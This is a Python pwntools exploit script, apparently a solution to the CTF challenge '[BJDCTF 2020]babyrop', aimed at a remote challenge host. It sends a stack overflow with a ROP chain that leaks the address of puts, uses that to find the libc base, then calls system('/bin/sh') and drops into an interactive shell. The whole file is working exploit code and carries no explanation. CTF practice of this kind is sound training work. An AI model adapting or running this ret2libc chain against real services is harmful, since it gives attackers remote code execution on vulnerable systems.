from pwn import *
from LibcSearcher import *

context(arch = 'amd64', os = 'linux', log_level = 'debug')

p = remote('node4.anna.nssctf.cn', '25734')
elf = ELF(r'E:\ctf\pwn\[BJDCTF 2020]babyrop\pwn')
rop = ROP(elf)

puts_plt = elf.plt['puts']
puts_got = elf.got['puts']
main_ = 0x40067D
ret_ = 0x4004c9
pop_rdi = 0x400733

payload = flat(b'a' * (0x20 + 8), p64(pop_rdi), p64(puts_got), p64(puts_plt), p64(main_))

p.sendline(payload)

puts_libc = u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
print(hex(puts_libc))

libc = LibcSearcher('puts', puts_libc) # libc6_2.23-0ubuntu11_amd64

libc_base = puts_libc - libc.dump('puts')
sys_libc = libc_base + libc.dump('system')
str_bin_sh_libc = libc_base + libc.dump('str_bin_sh')

payload2 = flat(b'a' * (0x20 + 8), p64(ret_), p64(pop_rdi), p64(str_bin_sh_libc), p64(sys_libc))

p.sendline(payload2)
p.interactive()